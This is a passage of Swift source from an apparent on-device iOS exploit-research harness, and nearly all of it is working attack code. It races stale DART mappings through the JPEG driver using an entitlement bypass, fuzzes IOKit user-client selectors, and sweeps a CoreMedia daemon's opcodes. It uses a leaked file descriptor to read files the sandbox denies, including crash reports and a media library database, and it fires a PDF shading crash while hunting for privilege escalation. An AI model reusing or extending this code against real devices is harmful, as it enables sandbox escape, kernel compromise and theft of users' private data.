        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "bgrace: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fSM    = dlsym(kit, "IOConnectCallStructMethod") else {
            return "bgrace: dlsym IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to: (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet   = unsafeBitCast(fGet,   to: (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen  = unsafeBitCast(fOpen,  to: (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task    = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias SMFn = @convention(c) (UInt32, UInt32, UnsafeRawPointer?, Int, UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let structM = unsafeBitCast(fSM,    to: SMFn.self)

        // Open JPEG client (entitlement bypass from stage C)
        var jpegConn: UInt32 = 0
        var jpegLive = false
        if let dict = ioMatch("AppleJPEGDriver") {
            let svc = ioGet(0, dict)
            if svc != 0 {
                if ioOpen(svc, task, 0, &jpegConn) == 0 && jpegConn != 0 {
                    var pow: UInt32 = 1
                    let ks8 = withUnsafeBytes(of: &pow) { p -> Int32 in
                        structM(jpegConn, 8, p.baseAddress!, 4, nil, nil)
                    }
                    jpegLive = UInt32(bitPattern: ks8) != 0xe00002bc
                    lines.append(String(format: "bgrace: JPEG open, s8=0x%08x jpegLive=%d",
                                        UInt32(bitPattern: ks8), jpegLive ? 1 : 0))
                }
            }
        }
        if !jpegLive { lines.append("bgrace: JPEG not live — run stage C first, then bgrace") }

        // MADV_DONTNEED (4): returns PAs to free list immediately; CPU VA stays valid
        // (reads zero on next access). DART mapping is unaffected by the CPU-side reclaim
        // — that is the Variant W stale window we are probing.
        // MADV_FREE_REUSABLE (7) was the prior value: it is a lazy purgeable marker that
        // does NOT immediately free pages (cpuIntact always true → no stale observation).
        let MADV_DONTNEED: Int32 = 4
        var reclaimObserved = 0
        var staleHits = 0
        let pageSize = Int(vm_page_size)
        let pressureBytes = pressureMB * 1024 * 1024

        for iter in 0..<iters {
            // 1. Allocate one anonymous page, fill with canary
            guard let base = mmap(nil, pageSize, PROT_READ | PROT_WRITE,
                                  MAP_ANON | MAP_PRIVATE, -1, 0),
                  base != MAP_FAILED else {
                lines.append("bgrace[\(iter)]: mmap failed errno=\(errno)"); continue
            }
            defer { munmap(base, pageSize) }
            var canaryBytes = [UInt8](Core.canaryPrefix)
            canaryBytes += [UInt8(iter & 0xFF), 0x42, 0x47, 0x52]
            base.assumingMemoryBound(to: UInt8.self)
                .withMemoryRebound(to: UInt8.self, capacity: canaryBytes.count) { p in
                for (i, b) in canaryBytes.enumerated() { p[i] = b }
            }

            // 1b. §4A MAPPING ACQUISITION — the step this command was missing.
            //     The device only ever maps a frame it is *shown*: reclaiming a
            //     page the driver has never seen cannot leave a stale mapping
            //     behind, which is why every earlier DONTNEED-first run could
            //     not observe one. Submit ONCE with the canary page INTACT so
            //     the driver takes the translation, then reclaim underneath it.
            var acquire: UInt32 = 0
            if jpegLive && jpegConn != 0 {
                let st = JPEGUserClient.encodeStruct(
                    width: 128, height: 128, encodeMode: 2,
                    srcPtr: UInt64(UInt(bitPattern: base)),
                    dstPtr: UInt64(UInt(bitPattern: base)),
                    size: UInt32(pageSize))
                let inB = st
                var outB = [UInt8](repeating: 0, count: 88)
                var oSz = 88
                let kr = inB.withUnsafeBytes { si -> Int32 in
                    outB.withUnsafeMutableBytes { so -> Int32 in
                        structM(jpegConn, 1, si.baseAddress!, 88, so.baseAddress!, &oSz)
                    }
                }
                acquire = UInt32(bitPattern: kr)
                lines.append(String(format: "bgrace[%d]: §4A s1 acquire → %@",
                                    iter, JPEGUserClient.describe(acquire)))
            }

            // 2. DONTNEED: immediately returns PAs to free list
            let mrc = Darwin.madvise(base, pageSize, MADV_DONTNEED)
            lines.append("bgrace[\(iter)]: madvise(DONTNEED) rc=\(mrc)")

            // 3. PT-churn: drive page-table allocation so freed PAs can be retyped as
            //    kernel PT pages (raises chance of the SPTM retype crossing the DART window)
            var churnArenas = [(UnsafeMutableRawPointer, Int)]()
            for _ in 0..<256 {
                if let p = mmap(nil, pageSize, PROT_READ|PROT_WRITE,
                                MAP_ANON|MAP_PRIVATE, -1, 0), p != MAP_FAILED {
                    p.storeBytes(of: UInt8(0), toByteOffset: 0, as: UInt8.self)
                    churnArenas.append((p, pageSize))
                }
            }
            for (p, len) in churnArenas { munmap(p, len) }

            // 4. Pressure to encourage XNU VM compaction
            if let p = malloc(pressureBytes) {
                for off in stride(from: 0, to: pressureBytes, by: pageSize) {
                    p.storeBytes(of: UInt8(0xAA), toByteOffset: off, as: UInt8.self)
                }
                Thread.sleep(forTimeInterval: 0.5)
                free(p)
            }

            // 5. Check canary: DONTNEED zeroes the page from CPU perspective
            let readBack = base.load(as: UInt32.self)
            let expected = UInt32(canaryBytes[0]) | (UInt32(canaryBytes[1]) << 8)
                         | (UInt32(canaryBytes[2]) << 16) | (UInt32(canaryBytes[3]) << 24)
            let cpuIntact = readBack == expected
            if !cpuIntact { reclaimObserved += 1 }
            lines.append(String(format: "bgrace[%d]: cpu 0x%08x %@ (want 0x%08x)",
                iter, readBack, cpuIntact ? "INTACT" : "WIPED", expected))

            // 6. JPEG DMA on the (possibly reclaimed) VA — stale-mapping probe
            //
            //    s1 struct layout (AppleJPEGDriverIOStruct, 88 bytes [O]):
            //      +0x14  u32   width
            //      +0x18  u16   height
            //      +0x2c  u32   encode_mode (2 = simplest branch in handler)
            //      +0x30  u64   ptr_30 — input buffer VA (DART DMA source)
            //      +0x48  u32   size
            //
            //    Stale-hit signal: CPU sees page wiped (!cpuIntact) but JPEG DMA
            //    succeeds (kr==0) — DART mapping survived the CPU reclaim.
            if jpegLive && jpegConn != 0 {
                var inBuf  = [UInt8](repeating: 0, count: 88)
                var outBuf = [UInt8](repeating: 0, count: 88)
                let srcPtr = UInt64(UInt(bitPattern: base))
                // width
                var w14: UInt32 = 128
                withUnsafeBytes(of: w14) { inBuf.replaceSubrange(0x14..<0x18, with: $0) }
                // height
                var h18: UInt16 = 128
                withUnsafeBytes(of: h18) { inBuf.replaceSubrange(0x18..<0x1a, with: $0) }
                // encode_mode = 2
                var em: UInt32 = 2
                withUnsafeBytes(of: em) { inBuf.replaceSubrange(0x2c..<0x30, with: $0) }
                // input buffer VA at +0x30 (DART source)
                withUnsafeBytes(of: srcPtr) { inBuf.replaceSubrange(0x30..<0x38, with: $0) }
                // buffer size
                var sz48: UInt32 = UInt32(pageSize)
                withUnsafeBytes(of: sz48) { inBuf.replaceSubrange(0x48..<0x4c, with: $0) }
                var sz = 88
                let kr = structM(jpegConn, 1, inBuf, 88, &outBuf, &sz)
                // Stale: CPU wiped the page but DMA succeeded → DART mapping survived
                let staleMapLive = !cpuIntact && (kr == 0)
                if staleMapLive { staleHits += 1 }
                lines.append(String(format: "bgrace[%d]: s1→0x%08x cpuWiped=%d dmaSuc=%d%@",
                    iter, UInt32(bitPattern: kr), cpuIntact ? 0 : 1, kr==0 ? 1 : 0,
                    staleMapLive ? " *** STALE MAP LIVE ***" : ""))
            }
        }
        if jpegConn != 0 { _ = ioClose(jpegConn) }
        lines.append(String(format: "bgrace: reclaimObserved=%d/%d staleHits=%d",
                            reclaimObserved, iters, staleHits))
        lines.append("bgrace: MEASURED (madvprobe, 2026-10-28) — MADV_DONTNEED, FREE,")
        lines.append("        FREE_REUSABLE(+REUSE) and PAGEOUT leave contents INTACT on this")
        lines.append("        build; they return NO frame. So reclaimObserved==0 is a property")
        lines.append("        of the primitive, NOT evidence about the driver, and this command")
        lines.append("        can no longer form the §4B condition by construction.")
        lines.append("bgrace: the releasing primitive is munmap — use `jrace` " +
                     "(default mode unmap) for the map→release→fire ordering")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - ioscall command (IOSurfaceRootUserClient selector harness)
    //
    // Why this exists. The IOSurface 27.2 fix adds a not-ready gate to a keyed
    // list lookup. That lookup is reachable from *selector 5* of
    // IOSurfaceRootUserClient, whose 9-instruction trampoline shows the shape:
    //
    //   ldr x1, [args, #0x10]     ; must be non-null else kIOReturnBadArgument
    //   mov x3, x0                ; the client
    //   ldr x2, [args, #0x30]     ; the 24-byte input struct
    //   ldr x0, [x0,     #0xe8]   ; the container the lookup runs on
    //   b   <lookup-or-insert>
    //
    // and the lookup keys on input_struct+8 paired with the client pointer.
    // So: key at +8 of the struct, and the non-null field at args+0x10 — which
    // is exactly what an ASYNC call supplies and a synchronous one does not.
    //
    // This command calls the selector for real and reports what comes back.
    // Nothing here writes to kernel memory; the worst expected outcome of a
    // malformed argument is an error return or a panic on a dev unit.
    private func cmdIOSCall(args: [String]) -> String {
        let sel = UInt32(args.first.flatMap { Int($0) } ?? 5)
        // Only an explicit "async" token selects the async path; every other
        // argument is a key=value setting, so positional guessing breaks.
        let mode = args.contains("async") ? "async" : "sync"
        // Target service, so this works as a general user-client selector
        // fuzzer rather than an IOSurface-only tool: every method reachable
        // from a sandboxed app is attack surface, and `svc=NAME` is how we find
        // out which ones actually answer.
        var service = "IOSurfaceRoot"
        for a in args where a.hasPrefix("svc=") {
            service = String(a.dropFirst(4))
        }
        var openType: UInt32 = 0
        for a in args where a.hasPrefix("type=") {
            openType = UInt32(a.dropFirst(5)) ?? 0
        }
        func hex(_ s: String) -> UInt64 {
            UInt64(s.hasPrefix("0x") ? String(s.dropFirst(2)) : s, radix: 16) ?? 0
        }
        var w0: UInt64 = args.count > 2 ? hex(args[2]) : 0
        var w1: UInt64 = args.count > 3 ? hex(args[3]) : 0
        var w2: UInt64 = args.count > 4 ? hex(args[4]) : 0
        // Key=value form for the struct payload (positional args collide with
        // the key=value settings, so `w0=…` is the reliable spelling).
        for a in args {
            if a.hasPrefix("w0=") { w0 = hex(String(a.dropFirst(3))) }
            if a.hasPrefix("w1=") { w1 = hex(String(a.dropFirst(3))) }
            if a.hasPrefix("w2=") { w2 = hex(String(a.dropFirst(3))) }
        }

        var lines = [String(format: "ioscall: svc=%@ sel=%u mode=%@ type=%u w0=%#llx w1=%#llx w2=%#llx",
                            service, sel, mode, openType, w0, w1, w2)]

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "ioscall: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fSM = dlsym(kit, "IOConnectCallStructMethod") else {
            return "ioscall: dlsym IOKit symbols missing\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias SMFn = @convention(c) (UInt32, UInt32, UnsafeRawPointer?, Int,
                                         UnsafeMutableRawPointer?, UnsafeMutablePointer<Int>?) -> Int32
        let syncCall = unsafeBitCast(fSM, to: SMFn.self)

        guard let dict = ioMatch(service) else {
            return lines.joined(separator: "\n") + "\n  IOServiceMatching(\(service)) failed\n"
        }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        guard svc != 0 else {
            return lines.joined(separator: "\n") + "\n  \(service) not found\n"
        }
        var conn: UInt32 = 0
        let ko = ioOpen(svc, task, openType, &conn)
        lines.append(String(format: "  IOServiceOpen kr=0x%08x conn=0x%x",
                            UInt32(bitPattern: ko), conn))
        guard ko == 0, conn != 0 else {
            return lines.joined(separator: "\n") + "\n"
        }
        defer { _ = ioClose(conn) }

        // Shape parameters. The candidate dispatch tables in this kext give
        // (scalarIn, structIn, scalarOut, structOut) per selector. The sweep
        // fires those shapes at the live client to find which table is the real
        // one — a question no static test in this toolchain can answer, because
        // cross-kext pointers are zero-on-disk import binds.
        func num(_ key: String, _ def: Int) -> Int {
            for a in args where a.hasPrefix(key + "=") {
                return Int(a.dropFirst(key.count + 1)) ?? def
            }
            return def
        }
        let si = max(num("si", 0), 0), st = max(num("st", 24), 0)
        let so = max(num("so", 0), 0), sto = max(num("sto", 0), 0)
        lines.append("  shape scalarIn=\(si) structIn=\(st) scalarOut=\(so) structOut=\(sto)")

        var input = [UInt64](repeating: 0, count: max(si, 1))
        // Scalar input values. Zero-only scalars mean a method that dispatches on
        // its first argument can only ever be probed in its "0" branch, which is
        // how most IOKit selectors distinguish operations (e.g. an index or a
        // command code). s0..s3 set them individually.
        for i in 0..<4 {
            for a in args where a.hasPrefix("s\(i)=") {
                let v = hex(String(a.dropFirst(3)))
                if i < input.count { input[i] = v }
            }
        }
        var structIn = [UInt8](repeating: 0, count: max(st, 1))
        var w = [w0, w1, w2]
        for i in 0..<3 where structIn.count >= (i + 1) * 8 {
            withUnsafeBytes(of: &w[i]) { structIn.replaceSubrange(i * 8..<(i + 1) * 8, with: $0) }
        }
        var output = [UInt64](repeating: 0, count: max(so, 1))
        var structOut = [UInt8](repeating: 0, count: max(sto, 1))
        // IOConnectCallMethod takes uint32_t* for the scalar count and size_t*
        // for the struct count — not the same integer width.
        var soCnt = UInt32(so)
        var stoCnt = sto

        guard let fCM = dlsym(kit, "IOConnectCallMethod") else {
            return lines.joined(separator: "\n") + "\n  IOConnectCallMethod missing\n"
        }
        typealias CMFn = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                         UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                         UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                         UnsafeMutablePointer<Int>?) -> Int32
        let genericCall = unsafeBitCast(fCM, to: CMFn.self)

        if mode == "async", let fAM = dlsym(kit, "IOConnectCallAsyncMethod") {
            typealias AMFn = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt64>?,
                                             UInt32, UnsafePointer<UInt64>?, UInt32,
                                             UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                             UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                             UnsafeMutablePointer<Int>?) -> Int32
            let asyncCall = unsafeBitCast(fAM, to: AMFn.self)
            var wake: UInt32 = 0
            _ = mach_port_allocate(mach_task_self_, MACH_PORT_RIGHT_RECEIVE, &wake)
            let refVal: UInt64 = args.count > 5 ? hex(args[5]) : 1
            var refs: [UInt64] = [refVal]
            let kr = structIn.withUnsafeBytes { src -> Int32 in
                structOut.withUnsafeMutableBytes { dst -> Int32 in
                    asyncCall(conn, sel, wake, &refs, 1, input, UInt32(si),
                              src.baseAddress!, st, &output, &soCnt,
                              dst.baseAddress!, &stoCnt)
                }
            }
            lines.append(String(format: "  ASYNC sel %u -> 0x%08x", sel, UInt32(bitPattern: kr)))
        } else {
            let kr = structIn.withUnsafeBytes { src -> Int32 in
                structOut.withUnsafeMutableBytes { dst -> Int32 in
                    genericCall(conn, sel, input, UInt32(si), src.baseAddress!, st,
                                &output, &soCnt, dst.baseAddress!, &stoCnt)
                }
            }
            lines.append(String(format: "  SYNC  sel %u -> 0x%08x", sel, UInt32(bitPattern: kr)))
        }
        lines.append("  0x0=success  0xe00002c2=BadArgument  0xe00002c7=Unsupported  0xe00002bc=Error/NotOpen")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: - fdleak (CoreMedia bytestream XPC descriptor vending)
    //
    // CVE-2026-112706, as reported by the Cinder27 research set. The claim is
    // that `com.apple.coremedia.mediaplaybackd.bytestream.xpc` accepts a
    // client-chosen absolute path in the 'Curl' create message, opens it with the
    // daemon's own credentials, and vends the descriptor back. Reachability is
    // already confirmed: `svclookup` resolved that name to port 0x4527 with no
    // entitlement, while mediaplaybackd / videodecoderd / audiodecoderd /
    // mediatoolboxd / mediaserverd all refused. What is untested is the data path.
    //
    // The control matters more than the result: our own open() on the target is
    // denied (verified: EPERM on both the file and its directory), so a vended
    // descriptor is access we could not otherwise obtain — and if that control
    // ever succeeds, this measurement means nothing.
    // MARK: - cmop (map the CoreMedia bytestream daemon's opcode dispatch)
    //
    // FigXPCCreateBasicMessage's first argument is a 4CC message type, so that
    // field is a dispatch key into the daemon. 'Curl' is the create arm that
    // vends descriptors; the reference reports 'read'/'fdsc'/'getL' as sealed
    // (-16158). Everything else is unmapped, and mapping it is the point: another
    // arm could reach different paths, or a different capability entirely.
    //
    // Pass 4CCs as arguments, or no arguments for a curated list. 'zzzz' is the
    // baseline: its reply is what "unknown opcode" looks like, and any opcode
    // whose reply differs from it is one the daemon actually knows.
    // MARK: - cmsweep (exhaustive 4CC opcode enumeration)
    //
    // Unknown opcodes answer in ~0.1 ms with a uniform -16158, so the whole 4CC
    // space is enumerable in one sitting. Resumable: `cmsweep <secs> <startIndex>`
    // and it prints the next index. Defaults: 60 s from index 0.
    private func cmdCMSweep(args: [String]) -> String {
        let secs = Double(args.first ?? "60") ?? 60
        let start = args.count > 1 ? (Int(args[1]) ?? 0) : 0
        let path = "/private/var/mobile/Media/iTunes_Control/iTunes/MediaLibrary.sqlitedb"
        return CMFdLeak.sweep(from: start, seconds: secs, path: path)
            .joined(separator: "\n") + "\n"
    }

    // MARK: - writefile / pdfdraw
    //
    // writefile exists because there is no file-transfer channel into the app
    // container: it takes base64 and writes it, so a seed built on the host can be
    // tested on-device without reimplementing the builder in Swift.
    //
    // pdfdraw renders a PDF's page 1 in-process through CGPDFDocument, which is the
    // path that reaches _cg_shading_type5_draw. It journals before and after,
    // because if the draw crashes the process then the SSH output is lost with it —
    // the journal is what makes the result legible afterwards.
    private var docDir: String {
        FileManager.default.urls(for: .documentDirectory, in: .userDomainMask).first?.path
            ?? (NSHomeDirectory() + "/Documents")
    }

    /// readfile — base64-out counterpart of writefile: pulls binary artifacts
    /// (sweep read-backs, journals) out of the container without a shell.
    /// readfile <name> [offset] [len] — offset/len optional, len caps chunk size.
    private func cmdReadFile(args: [String]) -> String {
        guard let name = args.first else { return "usage: readfile <name> [offset] [len]\n" }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        guard let fh = FileHandle(forReadingAtPath: path) else {
            return "readfile: no such file: \(name)\n"
        }
        defer { try? fh.close() }
        let offset = args.count > 1 ? (Int(args[1]) ?? 0) : 0
        if offset > 0 { try? fh.seek(toOffset: UInt64(offset)) }
        let data: Data
        if args.count > 2, let len = Int(args[2]), len > 0 {
            data = fh.readData(ofLength: len)
        } else {
            data = fh.readDataToEndOfFile()
        }
        return data.base64EncodedString() + "\n"
    }

    /// statfile — byte size of a Documents file (or absolute path). The
    /// shading journal is append-only and its dumps are up to ~40 KB, so the
    /// tail offset has to come from the file itself instead of a guess.
    private func cmdStatFile(args: [String]) -> String {
        guard let name = args.first else { return "usage: statfile <name>\n" }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        guard let attrs = try? FileManager.default.attributesOfItem(atPath: path),
              let size = attrs[.size] as? Int else {
            return "statfile: no such file: \(name)\n"
        }
        return "size=\(size)\n"
    }

    private func cmdWriteFile(args: [String]) -> String {
        guard args.count >= 2 else { return "usage: writefile <name> <base64>\n" }
        let name = args[0]
        guard let data = Data(base64Encoded: args.dropFirst().joined()) else {
            return "writefile: bad base64\n"
        }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        do {
            try data.write(to: URL(fileURLWithPath: path))
            return "writefile: \(data.count) bytes -> \(path)\n"
        } catch {
            return "writefile: failed: \(error)\n"
        }
    }


    // MARK: - remote-test subcommands (driven by lab/spby_remote.py)

    /// decmpfs: (none) run the sweep | log [N] tail the journal |
    /// vectors list what loadVectors() sees. Lets the host-side driver run
    /// the whole experiment over SSH without devicectl.
    private func cmdDecmpfs(args: [String]) -> String {
        switch args.first {
        case "log":
            let n = args.count > 1 ? (Int(args[1]) ?? 40) : 40
            let path = docDir + "/decmpfs_results.log"
            guard let raw = try? String(contentsOfFile: path, encoding: .utf8) else {
                return "decmpfs log: no journal at \(path)\n"
            }
            let lines = raw.split(separator: "\n", omittingEmptySubsequences: true)
            return lines.suffix(n).joined(separator: "\n") + "\n"
        case "repeat":
            let n = args.count > 1 ? (Int(args[1]) ?? 10) : 10
            return DecmpfsSweep.repeatSweep(times: n,
                                            only: Array(args.dropFirst(2)))
                .joined(separator: "\n") + "\n"
        case "groom":
            let gn = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            return DecmpfsSweep.groomSweep(times: gn)
                .joined(separator: "\n") + "\n"

        case "groom-ports":
            let gpn = args.count > 1 ? (Int(args[1]) ?? 3) : 3
            return DecmpfsSweep.groomPortsSweep(times: gpn)
                .joined(separator: "\n") + "\n"
        case "vectors":
            let vecs = DecmpfsSweep.loadVectors()
            var s = "decmpfs vectors: \(vecs.count) loadable\n"
            for v in vecs {
                s += "  \(v.name): decmpfs=\(v.decmpfs.count)B rfork=\(v.rfork.count)B "
                    + "original=\(v.original.count)B baseline_valid=\(v.baselineValid)\n"
            }
            return s
        default:
            return DecmpfsSweep.sweep().joined(separator: "\n") + "\n"
        }
    }

    /// append base64 data to a Documents-relative file, creating intermediate
    /// directories. Chunked remote pushes: first chunk via writefile, the
    /// rest via appendfile (writefile truncates and cannot mkdir).
    private func cmdAppendFile(args: [String]) -> String {
        guard args.count >= 2 else { return "usage: appendfile <name> <base64>\n" }
        let name = args[0]
        guard let data = Data(base64Encoded: args.dropFirst().joined()) else {
            return "appendfile: bad base64\n"
        }
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let dir = (path as NSString).deletingLastPathComponent
        try? FileManager.default.createDirectory(atPath: dir,
                                                 withIntermediateDirectories: true)
        if FileManager.default.fileExists(atPath: path),
           let fh = FileHandle(forWritingAtPath: path) {
            defer { try? fh.close() }
            fh.seekToEndOfFile()
            fh.write(data)
            return "appendfile: +\(data.count) bytes -> \(path)\n"
        }
        do {
            try data.write(to: URL(fileURLWithPath: path))
            return "appendfile: \(data.count) bytes -> \(path) (created)\n"
        } catch {
            return "appendfile: failed: \(error)\n"
        }
    }

    private func pdfNote(_ journal: String, _ line: String) {
        let text = "\(Date()): \(line)\n"
        if let h = FileHandle(forWritingAtPath: journal) {
            h.seekToEndOfFile()
            h.write(Data(text.utf8))
            h.closeFile()
        } else {
            try? text.write(toFile: journal, atomically: true, encoding: .utf8)
        }
    }

    private func cmdPDFDraw(args: [String]) -> String {
        let name = args.first ?? "crash_shading_type5.pdf"
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let journal = docDir + "/cg_journal.txt"
        let pid = ProcessInfo.processInfo.processIdentifier
        pdfNote(journal, "PRE  draw \(name) pid=\(pid)")

        guard let doc = CGPDFDocument(URL(fileURLWithPath: path) as CFURL),
              let page = doc.page(at: 1) else {
            pdfNote(journal, "FAIL open \(name)")
            return "pdfdraw: could not open \(path)\n"
        }
        guard let ctx = CGContext(data: nil, width: 200, height: 200, bitsPerComponent: 8,
                                  bytesPerRow: 0, space: CGColorSpaceCreateDeviceRGB(),
                                  bitmapInfo: CGImageAlphaInfo.premultipliedLast.rawValue) else {
            pdfNote(journal, "FAIL no-context")
            return "pdfdraw: no context\n"
        }
        ctx.drawPDFPage(page)
        pdfNote(journal, "POST draw \(name) SURVIVED")
        return "pdfdraw: draw returned — SURVIVED on this build (journal: \(journal))\n"
    }

    private func cmdDocDir(_ args: [String]) -> String {
        "container Documents: \(docDir)\njournal: \(docDir)/cg_journal.txt\n"
    }

    // MARK: - pdfpreview (out-of-process render test)
    //
    // The in-process draw crashes us, which proves the bug but is worthless for
    // escalation. The question that matters: when the SYSTEM renders the same PDF
    // (QuickLook preview), does the work happen in another process? If we present
    // the oracle and survive while the in-process draw kills us, the render is not
    // ours — and something else died instead.
    private final class QLSource: NSObject, QLPreviewControllerDataSource {
        let url: URL
        init(_ url: URL) { self.url = url }
        func numberOfPreviewItems(in controller: QLPreviewController) -> Int { 1 }
        func previewController(_ controller: QLPreviewController,
                               previewItemAt index: Int) -> QLPreviewItem { url as NSURL }
    }

    private func cmdPDFPreview(args: [String]) -> String {
        let name = args.first ?? "crash_shading_type5.pdf"
        let path = name.hasPrefix("/") ? name : (docDir + "/" + name)
        let journal = docDir + "/cg_journal.txt"
        guard FileManager.default.fileExists(atPath: path) else {
            return "pdfpreview: no such file \(path)\n"
        }
        let hold = Double(args.count > 1 ? (Double(args[1]) ?? 6) : 6)
        pdfNote(journal, "PRE  preview \(name)")

        let sem = DispatchSemaphore(value: 0)
        var status = "not-attempted"
        DispatchQueue.main.async {
            guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
                  let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
                  let root = win.rootViewController else {
                status = "no window"
                self.pdfNote(journal, "FAIL no window")
                sem.signal()
                return
            }
            let ql = QLPreviewController()
            let src = QLSource(URL(fileURLWithPath: path))
            ql.dataSource = src
            ql.currentPreviewItemIndex = 0
            // The data source is weak on QLPreviewController; keep it alive.
            objc_setAssociatedObject(ql, Unmanaged.passUnretained(src).toOpaque(),
                                     src, .OBJC_ASSOCIATION_RETAIN)
            root.present(ql, animated: false) {
                status = "presented"
                self.pdfNote(journal, "presented QLPreviewController")
                sem.signal()
            }
        }
        if sem.wait(timeout: .now() + 12) != .success {
            pdfNote(journal, "FAIL present timeout")
            return "pdfpreview: present timed out (\(status))\n"
        }
        if status != "presented" {
            return "pdfpreview: \(status)\n"
        }
        // Hold while the preview renders — that is when the shading is evaluated.
        Thread.sleep(forTimeInterval: hold)
        pdfNote(journal, "POST preview \(name) SURVIVED \(Int(hold))s")
        DispatchQueue.main.async {
            UIApplication.shared.connectedScenes
                .compactMap { $0 as? UIWindowScene }
                .flatMap { $0.windows }
                .first(where: { $0.isKeyWindow })?
                .rootViewController?.dismiss(animated: false)
        }
        return "pdfpreview: held \(Int(hold))s and SURVIVED — see \(journal)\n"
    }

    /// Present a file in QuickLook and hold while it renders. Extracted so the
    /// sweep can drive it repeatedly; returns false if the window never came up.
    private func presentPreview(path: String, hold: Double) -> Bool {
        let sem = DispatchSemaphore(value: 0)
        var presented = false
        DispatchQueue.main.async {
            guard let scene = UIApplication.shared.connectedScenes.first as? UIWindowScene,
                  let win = scene.windows.first(where: { $0.isKeyWindow }) ?? scene.windows.first,
                  let root = win.rootViewController else {
                sem.signal()
                return
            }
            let ql = QLPreviewController()
            let src = QLSource(URL(fileURLWithPath: path))
            ql.dataSource = src
            ql.currentPreviewItemIndex = 0
            objc_setAssociatedObject(ql, Unmanaged.passUnretained(src).toOpaque(),
                                     src, .OBJC_ASSOCIATION_RETAIN)
            root.present(ql, animated: false) {
                presented = true
                sem.signal()
            }
        }
        guard sem.wait(timeout: .now() + 12) == .success, presented else { return false }
        Thread.sleep(forTimeInterval: hold)
        DispatchQueue.main.async {
            UIApplication.shared.connectedScenes
                .compactMap { $0 as? UIWindowScene }
                .flatMap { $0.windows }
                .first(where: { $0.isKeyWindow })?
                .rootViewController?.dismiss(animated: false)
        }
        Thread.sleep(forTimeInterval: 0.8)
        return true
    }

    // MARK: - qltest (per-file attribution of system-renderer crashes)
    //
    // For each file: count QuickLookUIExtension crash reports, preview, count again.
    // The delta is attribution. This is the tool that turns "some preview crashed
    // something" into "THIS file crashed the extension", and it works for any
    // previewable type, not just PDF.
    //
    // A crash REPORT is only evidence for an escalation if its uid is privileged.
    // This reads each new report through the vended descriptor and extracts the
    // report's own `userID` + `procName`, so "something crashed" becomes "uid 0
    // crashed, here is the pulse", or refutes it.
    private func ipsIdentity(_ name: String) -> String {
        let path = "/private/var/mobile/Library/Logs/CrashReporter/" + name
        // Friendly process name from the filename (NAME-DATE-TIME[-N].ips).
        let base = name.replacingOccurrences(of: ".ips", with: "")
        let fname = base.split(separator: "-").dropLast(2).joined(separator: "-")
        let dump = CMFdLeak.readDump(path: path, limit: 400_000).joined(separator: "\n")
        func field(_ key: String) -> String? {
            guard let r = dump.range(of: "\"\(key)\"") else { return nil }
            let rest = dump[r.upperBound...]
            guard let colon = rest.firstIndex(of: ":") else { return nil }
            let after = rest[rest.index(after: colon)...]
            let val = after.prefix { $0 != "," && $0 != "\n" && $0 != "}" }
            let t = val.trimmingCharacters(in: .whitespaces)
                .trimmingCharacters(in: CharacterSet(charactersIn: "\""))
            return t.isEmpty ? nil : t
        }
        let uid = field("userID") ?? "?"
        let proc = field("procName") ?? String(fname)
        return "\(proc)(uid=\(uid))"
    }

    private func cmdQLTest(args: [String]) -> String {
        let files = args.isEmpty ? ["crash_shading_type5.pdf"] : args
        let hold = 4.0
        let crashDir = "/private/var/mobile/Library/Logs/CrashReporter"
        // Count EVERY new crash report, not just QuickLookUIExtension: an image
        // preview may die in a thumbnail or decode service instead, and counting
        // one process name would be blind to exactly the hits worth finding.
        func crashSet() -> Set<String> {
            Set(CMFdLeak.enumerateNames(path: crashDir, limit: 400)
